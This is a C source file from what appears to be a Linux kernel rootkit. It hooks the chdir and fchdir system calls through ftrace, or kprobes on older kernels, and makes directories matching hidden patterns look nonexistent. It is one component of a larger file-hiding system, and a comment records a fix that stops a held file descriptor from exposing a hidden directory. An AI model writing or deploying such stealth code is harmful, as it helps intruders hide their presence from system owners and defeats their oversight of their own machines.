#include "../include/core.h"
#include "../ftrace/hook_helper.h"
#include "../include/hiding_stat.h"
#include "../include/nch_str.h"
#include "../include/hiding_directory_def.h"

static asmlinkage long (*orig_chdir)(const struct pt_regs *);
static asmlinkage long (*orig_chdir32)(const struct pt_regs *);
static asmlinkage long (*orig_fchdir)(const struct pt_regs *);
static asmlinkage long (*orig_fchdir32)(const struct pt_regs *);

static notrace asmlinkage long hook_chdir(const struct pt_regs *regs) {
    const char __user *pathname = (const char __user *)regs->di;

    if (should_hide_path(pathname)) {
        return -ENOENT;
    }
    return orig_chdir(regs);
}

static notrace asmlinkage long hook_chdir32(const struct pt_regs *regs) {
    const char __user *pathname = (const char __user *)regs->bx;

    if (should_hide_path(pathname)) {
        return -ENOENT;
    }
    return orig_chdir32(regs);
}

/* v6.15 (critic finding): fchdir was not hooked, so a shell already
 * holding an fd to a hidden directory could still enter it. We cannot
 * re-check the path from an fd cheaply without path resolution, but we
 * CAN deny when the dentry name matches a hidden pattern — the same
 * cheap name test the getdents/stat layers use. */
static notrace asmlinkage long hook_fchdir(const struct pt_regs *regs) {
    int fd = (int)regs->di;
    struct fd f;
    struct file *fp;

    f = fdget(fd);
    fp = NCH_FD_FILE(f);
    if (!fp) {
        fdput(f);
        return orig_fchdir(regs);
    }
    if (fp->f_path.dentry && fp->f_path.dentry->d_name.name &&
        nch_should_hide_name(fp->f_path.dentry->d_name.name)) {
        fdput(f);
        return -ENOENT;
    }
    fdput(f);
    return orig_fchdir(regs);
}

static notrace asmlinkage long hook_fchdir32(const struct pt_regs *regs) {
    int fd = (int)regs->bx;
    struct fd f;
    struct file *fp;

    f = fdget(fd);
    fp = NCH_FD_FILE(f);
    if (!fp) {
        fdput(f);
        return orig_fchdir32(regs);
    }
    if (fp->f_path.dentry && fp->f_path.dentry->d_name.name &&
        nch_should_hide_name(fp->f_path.dentry->d_name.name)) {
        fdput(f);
        return -ENOENT;
    }
    fdput(f);
    return orig_fchdir32(regs);
}

#if LINUX_VERSION_CODE >= KERNEL_VERSION(4,17,0)
static struct ftrace_hook hooks[] = {
    HOOK("__x64_sys_chdir", hook_chdir, &orig_chdir),
    HOOK("__ia32_sys_chdir", hook_chdir32, &orig_chdir32),
    HOOK("__x64_sys_fchdir", hook_fchdir, &orig_fchdir),
    HOOK("__ia32_sys_fchdir", hook_fchdir32, &orig_fchdir32),
};
#else
/* <4.17: kprobe backend. The plain sys_* wrappers carry the C ABI on
 * both entry modes, so the path is rdi (same as x64). */
static notrace int kpf_chdir(struct pt_regs *regs)
{
    return nch_k_path_blocked((const char __user *)regs->di) ? -ENOENT : 0;
}
static notrace int kpf_fchdir(struct pt_regs *regs)
{
    struct fd f = fdget((int)regs->di);
    struct file *fp = NCH_FD_FILE(f);
    int ret = 0;
    if (fp && fp->f_path.dentry && fp->f_path.dentry->d_name.name &&
        nch_should_hide_name(fp->f_path.dentry->d_name.name))
        ret = -ENOENT;
    fdput(f);
    return ret;
}
static int (*kp_chdir)(struct pt_regs *);
static int (*kp_fchdir)(struct pt_regs *);
static struct ftrace_hook hooks[] = {
    HOOK("sys_chdir",  kpf_chdir,  &kp_chdir),
    HOOK("sys_fchdir", kpf_fchdir, &kp_fchdir),
};
#endif

notrace int hiding_chdir_init(void) {
    return fh_install_hooks_optional(hooks, ARRAY_SIZE(hooks));
}

notrace void hiding_chdir_exit(void) {
    fh_remove_hooks(hooks, ARRAY_SIZE(hooks));
}
